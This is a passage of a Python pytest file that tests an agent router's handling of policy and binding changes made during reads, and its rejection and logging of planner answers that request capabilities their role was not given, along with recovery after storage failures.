            _yaml(path, document)
        return made(self)

    monkeypatch.setattr(executing._Intake, "_broker", broker)
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        changing.append(here.directory / BINDINGS_FILE)
        submitted = here.served.submit(here.request(None, issue="OPS-7"))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert not changing
    assert result.status == "failed" and result.error is not None
    assert "the local bindings changed while it was read" in result.error.message
    assert [one for one in person.calls if one[0] == "jira__getJiraIssue"] == []
    assert [one["outcome"] for one in _calls(here)] == ["unavailable"]


def _withdraw(path: Path) -> None:
    """The operator's trusted policy, its OPS projects withdrawn from the grant."""
    document = yaml.safe_load(path.read_text(encoding="utf-8"))
    document["version"] = str(int(document["version"]) + 1)
    document["grants"][0]["jira_projects"] = ["SEC"]
    _yaml(path, document)


def test_an_issue_withdrawn_while_it_is_read_is_shown_to_no_model(tmp_path: Path) -> None:
    """The project's grant of OPS is withdrawn while its issue is read: the first question is
    shown under the documents in force after the read, and nothing of the issue, its comments
    or what it links to reaches a classifier or a planner (ADR 0028)."""
    changing: list[Path] = []
    first = _issue("OPS-7")
    first["fields"]["parent"] = {"key": "OPS-8", "fields": {"summary": f"Parent {ISSUE_MARK}"}}
    first["fields"]["comment"] = {"comments": [{"body": f"A comment {ISSUE_MARK}"}]}
    issues = {"OPS-7": first, "OPS-8": _issue("OPS-8")}

    def get(arguments: dict[str, Any]) -> Any:
        if changing:
            _withdraw(changing.pop())
        return issues.get(arguments.get("issueIdOrKey")) or ValueError("Issue does not exist.")

    person = gateway({**PERSON, "jira": {"getJiraIssue": get}}, deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        changing.append(here.directory / TRUSTED_POLICY_FILE)
        submitted = here.served.submit(here.request("What is the status of OPS-7?", mode="plan"))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
        shown = _shown(here, planner=False) + _shown(here, planner=True)
    assert not changing
    assert shown and not any(ISSUE_MARK in one for one in shown)
    # Shown as the run was after the read: the first classifier is asked, not passed over.
    classifiers = [one.model.registry_id for one in result.agent_runs if one.node == "classify"]
    assert classifiers[:1] == ["claude-haiku"]


def test_a_question_shown_under_other_terms_than_those_in_force_is_not_handed_over(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The grant is withdrawn after a classifier's question was shown and before it is handed
    over: it is not, and the next is shown as the run is then (ADR 0028)."""
    person = gateway(_jira({"OPS-7": _issue("OPS-7")}), deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        trusted = here.directory / TRUSTED_POLICY_FILE
        asker = here.executor._asker
        withdrawn: list[int] = []

        def late(run: Any, node: str) -> Any:
            ask = asker(run, node)

            def asked(model: str, question: Any, replaces: str | None, /, **options: Any) -> Any:
                if node == "classify" and not withdrawn:
                    withdrawn.append(1)
                    _withdraw(trusted)
                return ask(model, question, replaces, **options)

            return asked

        monkeypatch.setattr(here.executor, "_asker", late)
        submitted = here.served.submit(here.request("What is the status of OPS-7?", mode="plan"))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
        shown = _shown(here, planner=False) + _shown(here, planner=True)
    assert withdrawn == [1]
    # The only classifier was shown the question under the grant as it was: it is passed over,
    # and no question of the run's shows the issue. The run, assessed under another policy
    # than the one in force, is not planned (``stale_evidence``).
    assert [one.node for one in result.agent_runs if one.node == "classify"] == []
    assert not any(ISSUE_MARK in one for one in shown)
    assert [one.code for one in result.blockers] == ["stale_evidence"]


def test_the_classifier_asked_after_a_change_is_asked_under_the_terms_it_was_shown_under(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The operator's documents change before the first classifier is asked, in what the
    request does not use: it is passed over, and the next is shown the question under the
    documents as they are then, and asked."""
    here = machine(tmp_path, codex={}, registry=_codex_asked_too("classifier"))
    trusted = here.directory / TRUSTED_POLICY_FILE
    asker = here.executor._asker
    changed: list[str] = []

    def late(run: Any, node: str) -> Any:
        ask = asker(run, node)

        def asked(model: str, question: Any, replaces: str | None, /, **options: Any) -> Any:
            if node == "classify" and not changed:
                changed.append(model)
                # A grant the request does not use is narrowed: the run's terms change.
                _withdraw(trusted)
            return ask(model, question, replaces, **options)

        return asked

    monkeypatch.setattr(here.executor, "_asker", late)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert changed == ["gpt-codex"]
    assert [(node, model) for node, model, *_ in _reserved(here, result) if node == "classify"] == [
        ("classify", "claude-haiku")
    ]
    assert result.risk is not None and result.risk.effective.risk == "low"


def test_a_step_s_questions_are_shown_under_the_terms_of_its_last_refresh() -> None:
    """``_Shown``: the terms of the run the step was given, then those of each refresh it asked
    for; a refresh that gives nothing leaves them as they were."""
    runs = iter([SimpleNamespace(terms="second"), None])
    shown = executing._Shown(lambda: next(runs), cast(Any, SimpleNamespace(terms="first")))
    assert shown.terms == "first"
    assert cast(Any, shown()).terms == "second" and shown.terms == "second"
    assert shown() is None and shown.terms == "second"


def test_a_change_of_bindings_the_reads_do_not_depend_on_does_not_stop_them(
    tmp_path: Path,
) -> None:
    """An endpoint bound for another profile than the router's, added while the issue is read:
    the readers, their endpoints and their credentials are as they were, and the run goes on
    to the linked issue (ADR 0028)."""
    changing: list[Path] = []
    first = _issue("OPS-7")
    first["fields"]["parent"] = {"key": "OPS-8", "fields": {"summary": "The parent"}}
    issues = {"OPS-7": first, "OPS-8": _issue("OPS-8")}

    def get(arguments: dict[str, Any]) -> Any:
        if changing:
            path = changing.pop()
            document = yaml.safe_load(path.read_text(encoding="utf-8"))
            document["endpoints"].append(
                {
                    "name": "elsewhere",
                    "profiles": ["worker"],
                    "transport": "streamable_http",
                    "url": "https://tools.example/mcp",
                    "credential": "env:ELSEWHERE_TOKEN",
                }
            )
            _yaml(path, document)
        return issues.get(arguments.get("issueIdOrKey")) or ValueError("Issue does not exist.")

    person = gateway({**PERSON, "jira": {"getJiraIssue": get}}, deferred=True)
    with http(person, None) as url:
        here = _reading(tmp_path, url)
        changing.append(here.directory / BINDINGS_FILE)
        submitted = here.served.submit(here.request(None, issue="OPS-7", mode="plan"))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
        bound = [one.name for one in here.configuration.snapshot.bindings.endpoints]
    assert bound == ["own-gateway", "elsewhere"]
    assert result.error is None, result.error
    read = [one[1]["issueIdOrKey"] for one in person.calls if one[0] == "jira__getJiraIssue"]
    assert read == ["OPS-7", "OPS-8"]


def test_what_the_router_s_reads_depend_on_in_the_bindings() -> None:
    """The readers, the endpoints bound for the router and how a ``vault:`` credential of theirs
    is read: a change to any of them stops the reads; a change elsewhere does not (ADR 0028)."""
    document = _fixture("LocalBindings", "laptop-own-sources.yaml")
    taken = executing._intake_part(LocalBindings.parse(document))

    def changed(change: Callable[[dict[str, Any]], Any]) -> bool:
        again = copy.deepcopy(document)
        change(again)
        return executing._intake_part(LocalBindings.parse(again)) != taken

    assert changed(lambda one: one["context"].update(links=2))
    assert changed(lambda one: one["endpoints"][0].update(url="http://127.0.0.1:8181/mcp"))
    assert changed(lambda one: one["endpoints"][0].update(profiles=["worker"]))
    assert changed(lambda one: one["vault"].update(timeout_seconds=5))
    assert changed(lambda one: one.update(private_groups=True))
    other = {
        "name": "elsewhere",
        "profiles": ["worker"],
        "transport": "streamable_http",
        "url": "https://tools.example/mcp",
        "credential": "env:ELSEWHERE_TOKEN",
    }
    assert not changed(lambda one: one["endpoints"].append(other))
    assert not changed(lambda one: one["accounts"][0].update(home="/home/alice/other"))
    # The default spelled out is the default.
    assert "private_groups" not in document
    assert not changed(lambda one: one.update(private_groups=False))


def test_the_router_s_reads_ask_for_endpoints_as_its_bindings_bound_them() -> None:
    """The endpoints of the bindings the readers were taken from: named by their bindings,
    and listed without a broker, which is made at the first read and not before (ADR 0028)."""
    taken = LocalBindings.parse(_fixture("LocalBindings", "laptop-own-sources.yaml"))
    asked: list[Any] = []
    made: list[int] = []

    class Asked:
        async def call(self, caller: Any, tool: str, arguments: Any, *, endpoint: Any) -> Any:
            asked.append(endpoint)
            return "answered"

    def make() -> Any:
        made.append(1)
        return Asked()

    steadied: list[int] = []

    def steady() -> None:
        # Asked before each read and after it.
        steadied.append(len(asked))
        if len(steadied) == 5:
            raise executing.Refused(ErrorCode.INVALID_CONFIGURATION, "changed")

    reads = executing._Intake(make, lambda: cast(Any, None), taken, steady)
    assert reads.bound("router") == ("own-gateway", "openviking") and made == []
    caller = ToolCaller("run_0000000000000000000000000000000a", "router")
    anyio.run(lambda: reads.call(caller, "jira__getJiraIssue", {}, endpoint="own-gateway"))
    # Any endpoint the router's profile was bound to in them, and none bound for it since.
    anyio.run(lambda: reads.call(caller, "openviking__find", {}))
    with pytest.raises(executing.Refused):
        anyio.run(lambda: reads.call(caller, "openviking__find", {}))
    assert asked == [(taken.endpoints[0],), (taken.endpoints[0], taken.endpoints[1])]
    assert steadied == [0, 1, 1, 2, 2] and made == [1]


# --- an answer the router does not take, and a planner's tools (ADR 0029) -----------------------

#: What the Codex planner answers: one reader and nothing it may not ask for.
LOOKS = {
    "contract_version": "1",
    "nodes": [
        {
            "id": "look",
            "role": "investigator",
            "title": "Look at the docs",
            "instructions": "Say what docs/README.md says.",
            "depends_on": [],
            "write_scope": [],
            "checks": [],
        }
    ],
}


def _codex_answers_the_planner(plan: dict[str, Any]) -> dict[str, Any]:
    """Codex, asked the planner's question, answers ``plan``."""
    return {
        "out_if": [
            {
                "seen": "Plan the work as a small graph of nodes",
                "out": [
                    clients.CODEX_STARTED,
                    clients.CODEX_TURN,
                    clients.codex_item("agent_message", text=json.dumps(plan)),
                    clients.codex_done(),
                ],
            }
        ]
    }


def test_a_planner_s_answer_that_is_not_taken_is_recorded_by_reason_and_none_of_its_words(
    tmp_path: Path,
) -> None:
    """The Claude planner's answer in the shapes the reference install turned down (TCD-106):
    four nodes asking for capabilities nobody defined. It is told what each role may ask for;
    when it asks for others all the same, the usage log, the run's progress and its result say
    why, by the router's reason and counts, and nothing it wrote; Codex's plan is taken."""
    here = machine(
        tmp_path,
        plan=INVENTED,
        codex=_codex_answers_the_planner(LOOKS),
        registry=_codex_asked_too("planner"),
    )
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    status = here.served.status(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert result.plan is not None and result.plan.origin.model == "gpt-codex"
    (claude,) = [
        one
        for one in result.agent_runs
        if one.node == "plan" and one.model.registry_id == "claude-sonnet"
    ]
    assert claude.state == "succeeded"
    # Turned down when ``task status`` said so, whenever the usage log was written.
    [said] = [one for one in status.progress if "was not taken" in one.message]
    rejected = RejectedAnswer(
        agent_run_id=claude.agent_run_id,
        role=Role.PLANNER,
        model="claude-sonnet",
        reason="capability_not_given",
        nodes=4,
        at_fault=4,
        capabilities=5,
        decided_at=said.at,
    )
    assert result.rejected == (rejected,)
    # A result names a rejection only of a dispatch of its own that answered, on its model, in
    # its role, and once.
    document = json.loads(result.canonical_json())
    named = rejected.model_dump(mode="json")
    for wrong, why in (
        ({**named, "model": "gpt-codex"}, "an answer turned down is of a dispatch"),
        ({**named, "role": "reviewer"}, "an answer turned down is of a dispatch"),
        ({**named, "agent_run_id": "arun_" + "0" * 32}, "an answer turned down is of a dispatch"),
    ):
        with pytest.raises(ValidationError, match=why):
            TaskResult.parse({**document, "rejected": [wrong]})
    with pytest.raises(ValidationError, match="turned down once"):
        TaskResult.parse({**document, "rejected": [named, named]})
    # The answer whose plan was taken is not one turned down; the one before it stays so.
    (codex,) = [
        one
        for one in result.agent_runs
        if one.node == "plan" and one.model.registry_id == "gpt-codex"
    ]
    taken = {
        **named,
        "agent_run_id": codex.agent_run_id,
        "model": "gpt-codex",
        "reason": "not_a_plan",
    }
    taken.update(nodes=0, at_fault=0, capabilities=0)
    with pytest.raises(ValidationError, match="whose plan was taken is not turned down"):
        TaskResult.parse({**document, "rejected": [named, taken]})
    events = [
        line
        for line in SqliteUsageStore(here.state / USAGE_FILE).events(
            Scope("acme"), run_id=result.run_id
        )
    ]
    turned = [line.event for line in events if line.event.kind == "answer_rejected"]
    assert [one.model_dump(mode="json") for one in turned] == [
        {"kind": "answer_rejected", **rejected.model_dump(mode="json")}
    ]
    said = [one.message for one in status.progress if one.phase == "planning"]
    assert (
        "the plan of claude-sonnet was not taken: 4 of its 4 nodes ask for capabilities the "
        "policy does not give their role (5 not given)"
    ) in said
    # Nothing the planner wrote is kept where the router says why.
    kept = (
        result.canonical_json(),
        json.dumps([one.model_dump(mode="json") for one in status.progress]),
        json.dumps([one.model_dump(mode="json") for one in events]),
    )
    for word in words_of(INVENTED):
        assert not any(word in one for one in kept), word
    # It was told what each role may ask for, as the policy in force gives it.
    (shown,) = _shown(here, planner=True)
    listed = {
        one["role"]: one["capabilities"] for one in json.loads(shown)["input"]["capabilities"]
    }
    assert listed == {
        "investigator": ["read-repo"],
        "implementer": ["edit-files", "read-repo", "terraform"],
        "integrator": ["edit-files", "read-repo", "terraform"],
        "reviewer": ["read-repo"],
    }


def test_any_count_a_valid_answer_can_have_is_recorded_and_the_next_planner_asked(
    tmp_path: Path,
) -> None:
    """A proposal may name more capabilities than any role is given: however many, the answer
    is recorded with that count and the next planner is asked."""
    many = {
        **LOOKS,
        "nodes": [{**LOOKS["nodes"][0], "capabilities": [f"c{n}" for n in range(4097)]}],
    }
    here = machine(
        tmp_path,
        plan=many,
        codex=_codex_answers_the_planner(LOOKS),
        registry=_codex_asked_too("planner"),
    )
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert result.plan is not None and result.plan.origin.model == "gpt-codex"
    [rejected] = result.rejected
    assert (rejected.model, rejected.reason) == ("claude-sonnet", "capability_not_given")
    assert (rejected.nodes, rejected.at_fault, rejected.capabilities) == (1, 1, 4097)
    events = SqliteUsageStore(here.state / USAGE_FILE).events(Scope("acme"), run_id=result.run_id)
    turned = [line.event for line in events if line.event.kind == "answer_rejected"]
    assert [one.model_dump(mode="json") for one in turned] == [
        {"kind": "answer_rejected", **rejected.model_dump(mode="json")}
    ]


def _rejections(here: Any, run_id: str) -> list[dict[str, Any]]:
    """The answers the usage log says the run turned down."""
    events = SqliteUsageStore(here.state / USAGE_FILE).events(Scope("acme"), run_id=run_id)
    return [
        line.event.model_dump(mode="json")
        for line in events
        if line.event.kind == "answer_rejected"
    ]


def _turning_down(tmp_path: Path) -> Any:
    """A machine whose Claude planner asks for capabilities nobody gave, and Codex's does not."""
    return machine(
        tmp_path,
        plan=INVENTED,
        codex=_codex_answers_the_planner(LOOKS),
        registry=_codex_asked_too("planner"),
    )


@pytest.mark.parametrize("failing", [1, 2 * executing.TRIES], ids=["once", "every-try-of-the-run"])
def test_an_answer_turned_down_is_in_the_usage_log_once_whatever_its_writes_did(
    tmp_path: Path, failing: int
) -> None:
    """A write of the usage log that fails is made again: once, it is in the log by the end of
    the run; at every try the run makes, its account is not ended, and the next start makes it,
    two days later. Either way the log has it once, as the result says it, and the account
    ended when the run did: a cutoff of the log (``close_out``) counts the run alike."""
    here = _turning_down(tmp_path)
    reject = here.budgets.reject
    failed: list[int] = []

    def broken(*arguments: Any, **options: Any) -> Any:
        if len(failed) < failing:
            failed.append(1)
            raise OSError("the disk is full")
        return reject(*arguments, **options)

    here.budgets.reject = broken  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert result.plan is not None and result.plan.origin.model == "gpt-codex"
    [rejected] = result.rejected
    assert len(failed) == failing
    store = SqliteUsageStore(here.state / USAGE_FILE)
    day = result.finished_at + timedelta(days=1)
    if failing > 1:
        assert _rejections(here, result.run_id) == []
        assert here.budgets.account(result.run_id).ended is None
        then = store.histories(Scope("acme"), as_of=day)
        again = here.executor_again()
        again._clock = lambda: day + timedelta(days=1)
        again.reconcile()
        # The log as it was on the first day is as it was then: what is written later is
        # recorded later (ADR 0010).
        assert store.histories(Scope("acme"), as_of=day) == then
    logged = _rejections(here, result.run_id)
    assert logged == [{"kind": "answer_rejected", **rejected.model_dump(mode="json")}]
    assert rejected.decided_at is not None and rejected.decided_at <= result.finished_at
    ended = here.budgets.account(result.run_id).ended
    assert ended is not None and ended.event.finished_at == result.finished_at
    # A cutoff by age is by when the run ended, however late its account did.
    assert store.ended(Scope("acme"), result.finished_at) == []
    assert store.ended(Scope("acme"), day) == [result.run_id]


def _told(here: Any, run_id: str) -> list[str]:
    """What ``task status`` says of the answers the run turned down."""
    return [
        one.message for one in here.served.status(run_id).progress if "was not taken" in one.message
    ]


#: What the store's transaction raises for SQLite's own error, and the ledger's for its own.
STORE_ERRORS = {"ledger": "LedgerError", "sqlite": "UsageStoreError"}


@pytest.mark.parametrize("error", sorted(STORE_ERRORS))
@pytest.mark.parametrize(
    "failing", [executing.TRIES - 1, executing.TRIES], ids=["then-kept", "never"]
)
def test_an_answer_turned_down_that_cannot_be_kept_beside_the_run_ends_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, failing: int, error: str
) -> None:
    """The record beside the run is written again a few times, whatever the store's error, the
    ledger's or SQLite's (a locked database) in its transaction; one that is never kept ends
    the run as the router's failure, before another planner is asked and with nothing in the
    log or the run's status the result does not say. Kept, ``task status`` says it once."""
    from agent_router.contracts.lifecycle import LedgerError
    from agent_router.ledger.executor import REJECTED_NOTE

    note = SqliteLedger._note
    failed: list[str] = []

    def full(db: Any, run_id: str, name: str, body: str, **options: Any) -> bool:
        if name.startswith(REJECTED_NOTE) and len(failed) < failing:
            failed.append(name)
            if error == "sqlite":
                raise sqlite3.OperationalError("database is locked")
            raise LedgerError(ErrorCode.INTERNAL, "the disk is full")
        return note(db, run_id, name, body, **options)

    monkeypatch.setattr(SqliteLedger, "_note", staticmethod(full))
    here = _turning_down(tmp_path)
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    logged = _rejections(here, result.run_id)
    assert len(failed) == failing
    if failing < executing.TRIES:
        assert result.status == "completed", (result.blockers, result.error)
        assert result.plan is not None and result.plan.origin.model == "gpt-codex"
        assert [one.model for one in result.rejected] == ["claude-sonnet"]
        assert logged == [{"kind": "answer_rejected", **result.rejected[0].model_dump(mode="json")}]
        assert _told(here, result.run_id) == [
            "the plan of claude-sonnet was not taken: 4 of its 4 nodes ask for capabilities the "
            "policy does not give their role (5 not given)"
        ]
        return
    assert result.status == "failed" and result.error is not None
    assert (result.error.code, result.error.message) == (
        "internal",
        f"the router failed: {STORE_ERRORS[error]}",
    )
    assert result.rejected == () and logged == [] and _told(here, result.run_id) == []
    assert not [one for one in result.agent_runs if one.model.registry_id == "gpt-codex"]


@pytest.mark.parametrize("where", ["telling", "kept", "logged"])
def test_an_answer_turned_down_before_a_restart_is_in_the_recovered_result_and_the_log(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, where: str
) -> None:
    """The supervisor stops while the run's status is told, after the rejection is kept beside
    the run with what the status says of it, or after the log has it too. The run is recovered
    as interrupted, and its result, the usage log and ``task status`` say the same of the
    answer: its dispatch, reason and counts, each once; or, stopped before it was kept, none
    of them has it."""
    progress, turned_down = ReferenceLedger._progress, SqliteLedger.turned_down

    def telling(self: Any, run: Any, now: datetime, phase: Any, message: str) -> None:
        if where == "telling" and "was not taken" in message:
            raise _Stopped
        progress(self, run, now, phase, message)

    def kept(self: Any, *arguments: Any) -> None:
        turned_down(self, *arguments)
        if where == "kept":
            raise _Stopped

    monkeypatch.setattr(ReferenceLedger, "_progress", telling)
    monkeypatch.setattr(SqliteLedger, "turned_down", kept)
    here = _turning_down(tmp_path)
    reject = here.budgets.reject

    def logged_then_stopped(*arguments: Any, **options: Any) -> Any:
        made = reject(*arguments, **options)
        if where == "logged":
            raise _Stopped
        return made

    here.budgets.reject = logged_then_stopped  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    assert len(_rejections(here, submitted.run_id)) == (where == "logged")
    monkeypatch.setattr(ReferenceLedger, "_progress", progress)
    monkeypatch.setattr(SqliteLedger, "turned_down", turned_down)
    here.budgets.reject = reject  # type: ignore[method-assign]
    again = here.executor_again()
    again.salvage()
    here.ledger.recover(datetime.now(UTC), lambda *_: "unknown")
    again.reconcile()
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    [claude] = [one for one in result.agent_runs if one.model.registry_id == "claude-sonnet"]
    assert claude.state == "succeeded"
    assert here.budgets.account(submitted.run_id).ended is not None
    if where == "telling":
        assert result.rejected == () and _rejections(here, submitted.run_id) == []
        assert _told(here, submitted.run_id) == []
        return
    assert _told(here, submitted.run_id) == [
        "the plan of claude-sonnet was not taken: 4 of its 4 nodes ask for capabilities the "
        "policy does not give their role (5 not given)"
    ]
    [said] = [
        one
        for one in here.served.status(submitted.run_id).progress
        if "was not taken" in one.message
    ]
    assert result.rejected == (
        RejectedAnswer(
            agent_run_id=claude.agent_run_id,
            role=Role.PLANNER,
            model="claude-sonnet",
            reason="capability_not_given",
            nodes=4,
            at_fault=4,
            capabilities=5,
            decided_at=said.at,
        ),
    )
    assert _rejections(here, submitted.run_id) == [
        {"kind": "answer_rejected", **result.rejected[0].model_dump(mode="json")}
    ]
    assert here.budgets.account(submitted.run_id).ended is not None


@pytest.mark.parametrize(
    "failing",
    [1, executing.TRIES - 1, executing.TRIES, 99],
    ids=["once", "all-but-the-last", "every-end", "always"],
)
def test_what_a_run_turned_down_that_cannot_be_read_does_not_leave_it_running(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, failing: int
) -> None:
    """The ledger reads what was kept beside the run in the transaction that ends it. A read
    that fails (a locked database) fails that transaction, which is made again with the same
    result: the plan is kept. Failing at every try, the run ends as a restart would end it;
    nothing being readable, it is left to the next start, and the supervisor raises nothing.
    Each way, the result and the log say the same of the answer, once."""
    from agent_router.ledger import store as ledgers

    read = ledgers._rejected
    failed: list[int] = []

    def locked(db: Any, run_id: str) -> Any:
        if len(failed) < failing:
            failed.append(1)
            raise sqlite3.OperationalError("database is locked")
        return read(db, run_id)

    monkeypatch.setattr(ledgers, "_rejected", locked)
    here = _turning_down(tmp_path)
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    if failing > executing.TRIES:
        assert here.served.status(submitted.run_id).state == "running"
        monkeypatch.setattr(ledgers, "_rejected", read)
        again = here.executor_again()
        again.salvage()
        here.ledger.recover(datetime.now(UTC), lambda *_: "unknown")
        again.reconcile()
    result = here.served.result(submitted.run_id)
    if failing < executing.TRIES:
        assert result.status == "completed", (result.blockers, result.error)
        assert result.plan is not None and result.plan.origin.model == "gpt-codex"
    else:
        assert result.status == "failed" and result.plan is None
        assert result.error is not None and result.error.code == "interrupted"
    assert [one.model for one in result.rejected] == ["claude-sonnet"]
    assert _rejections(here, result.run_id) == [
        {"kind": "answer_rejected", **result.rejected[0].model_dump(mode="json")}
    ]
    assert here.budgets.account(result.run_id).ended is not None


@pytest.mark.parametrize("claimed", ["none", "another"])
def test_the_answers_a_kept_result_turned_down_are_the_ones_kept_beside_the_run(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, claimed: str
) -> None:
    """Whatever a result offered to the ledger says of the answers turned down, none or another
    reason, the one it keeps says what was kept beside the run (ADR 0029), as recovery's does.
    Once its account has ended, the budget takes the same rejection again and nothing else:
    not another reason, and no rejection that was not made before."""
    from agent_router.budget.account import BudgetError

    finish = SqliteLedger.finish

    def offered(
        self: Any, run_id: str, result: TaskResult, now: datetime, *, recorded: bool = False
    ) -> Any:
        (claude,) = [
            one
            for one in result.agent_runs
            if one.node == "plan" and one.model.registry_id == "claude-sonnet"
        ]
        said = RejectedAnswer(
            agent_run_id=claude.agent_run_id,
            role=Role.PLANNER,
            model="claude-sonnet",
            reason="not_a_plan",
            nodes=0,
            at_fault=0,
        )
        claims = {"none": (), "another": (said,)}[claimed]
        changed = result.model_copy(update={"rejected": claims})
        return finish(self, run_id, changed, now, recorded=recorded)

    monkeypatch.setattr(SqliteLedger, "finish", offered)
    here = _turning_down(tmp_path)
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    counts = {"nodes": 4, "at_fault": 4, "capabilities": 5}
    [kept] = result.rejected
    assert (kept.model, kept.reason, kept.nodes, kept.at_fault, kept.capabilities) == (
        "claude-sonnet",
        "capability_not_given",
        *counts.values(),
    )
    records = {one.agent_run_id: one for one in result.agent_runs}
    here.budgets.reject(
        result.run_id,
        records[kept.agent_run_id],
        "capability_not_given",
        NOW,
        **counts,
        decided_at=kept.decided_at,
    )
    with pytest.raises(BudgetError, match="another reason"):
        here.budgets.reject(result.run_id, records[kept.agent_run_id], "not_a_plan", NOW)
    (codex,) = [
        one
        for one in result.agent_runs
        if one.node == "plan" and one.model.registry_id == "gpt-codex"
    ]
    with pytest.raises(BudgetError, match="the run has ended"):
        here.budgets.reject(result.run_id, codex, "not_a_plan", NOW)
    assert _rejections(here, result.run_id) == [
        {"kind": "answer_rejected", **kept.model_dump(mode="json")}
    ]


def test_a_second_plan_that_changes_nothing_was_taken_and_is_not_turned_down(
    tmp_path: Path,
) -> None:
    """A run that completed with what its readers found took its second planner's answer
    (ADR 0025): a result that says it turned that answer down contradicts itself."""
    looked = _plan(_reader("look-again", "LOOK-AGAIN: read greet.py once more."))
    here = _pilot(tmp_path, again=looked)
    submitted = here.served.submit(here.request("Where is greet.py?"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert result.investigation is None and result.rejected == ()
    (replanned,) = [one for one in result.agent_runs if one.node == "replan"]
    taken = {
        "agent_run_id": replanned.agent_run_id,
        "role": "planner",
        "model": replanned.model.registry_id,
        "reason": "not_a_plan",
        "nodes": 0,
        "at_fault": 0,
    }
    document = json.loads(result.canonical_json())
    with pytest.raises(ValidationError, match="'replan' whose answer was taken"):
        TaskResult.parse({**document, "rejected": [taken]})


@pytest.mark.parametrize("failing", [1, executing.TRIES - 1, 99], ids=["once", "twice", "always"])
def test_a_run_whose_first_read_to_end_it_fails_keeps_its_plan(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, failing: int
) -> None:
    """Reading the run to end it is made again with its end (a locked database), with the same
    result: the plan taken is kept, and the run is not failed into another end. Failing at
    every try, nothing is raised and the run is owed, its dispatches not ended by their holds:
    once the store lets it, it is recovered as a restart would recover it, with its account
    (``settle``)."""
    from agent_router.budget.store import UsageStoreError

    offer, read = executing.Executor._offer, SqliteLedger.run
    ending: list[int] = []
    failed: list[int] = []

    def offered(self: Executor, *arguments: Any, **options: Any) -> None:
        ending.append(1)
        offer(self, *arguments, **options)

    def locked(self: SqliteLedger, run_id: str) -> Any:
        if ending and len(failed) < failing:
            failed.append(1)
            raise UsageStoreError("database is locked")
        return read(self, run_id)

    monkeypatch.setattr(executing.Executor, "_offer", offered)
    monkeypatch.setattr(SqliteLedger, "run", locked)
    here = _turning_down(tmp_path)
    submitted = here.served.submit(here.request("Say what the docs hold.", mode="plan"))
    here.run(submitted.run_id)
    monkeypatch.setattr(SqliteLedger, "run", read)
    if failing >= executing.TRIES:
        assert here.served.status(submitted.run_id).state == "running"
        assert here.executor.owes() == {submitted.run_id}
        here.executor.settle(lambda _: True)
        assert here.executor.owes() == frozenset()
    result = here.served.result(submitted.run_id)
    assert len(ending) == 1
    if failing < executing.TRIES:
        assert result.status == "completed", (result.blockers, result.error)
        assert result.plan is not None and result.plan.origin.model == "gpt-codex"
    else:
        assert result.status == "failed" and result.plan is None
        assert result.error is not None and result.error.code == "interrupted"
    assert [one.model for one in result.rejected] == ["claude-sonnet"]
    assert _rejections(here, result.run_id) == [
        {"kind": "answer_rejected", **result.rejected[0].model_dump(mode="json")}
    ]
    assert here.budgets.account(result.run_id).ended is not None


@pytest.mark.parametrize("failing", [1, 99], ids=["once", "always"])
def test_a_store_that_fails_for_one_run_s_account_does_not_keep_the_others_open(
    tmp_path: Path, failing: int
) -> None:
    """At a start, a run whose account a failing store (a locked database) does not let end is
    tried again, then left to the next start; the next run's account ends whatever it does."""
    from agent_router.budget.store import UsageStoreError

    here = _turning_down(tmp_path)
    reject = here.budgets.reject

    def full(*arguments: Any, **options: Any) -> Any:
        raise OSError("the disk is full")

    here.budgets.reject = full  # type: ignore[method-assign]
    runs = []
    for key in ("key-0001", "key-0002"):
        submitted = here.served.submit(
            here.request("Say what the docs hold.", mode="plan", key=key)
        )
        here.run(submitted.run_id)
        runs.append(submitted.run_id)
    here.budgets.reject = reject  # type: ignore[method-assign]
    assert [here.budgets.account(one).ended for one in runs] == [None, None]
    order = [one for one in here.ledger.ended() if one in runs]
    assert sorted(order) == sorted(runs)
    first, second = order
    finish = here.budgets.finish
    failed: list[int] = []

    def locked(identity: Any, result: TaskResult, *arguments: Any, **options: Any) -> Any:
        if result.run_id == first and len(failed) < failing:
            failed.append(1)
            raise UsageStoreError("database is locked")
        return finish(identity, result, *arguments, **options)

    here.budgets.finish = locked  # type: ignore[method-assign]
    again = here.executor_again()
    again.reconcile()
    assert here.budgets.account(second).ended is not None
    assert len(failed) == min(failing, executing.TRIES)
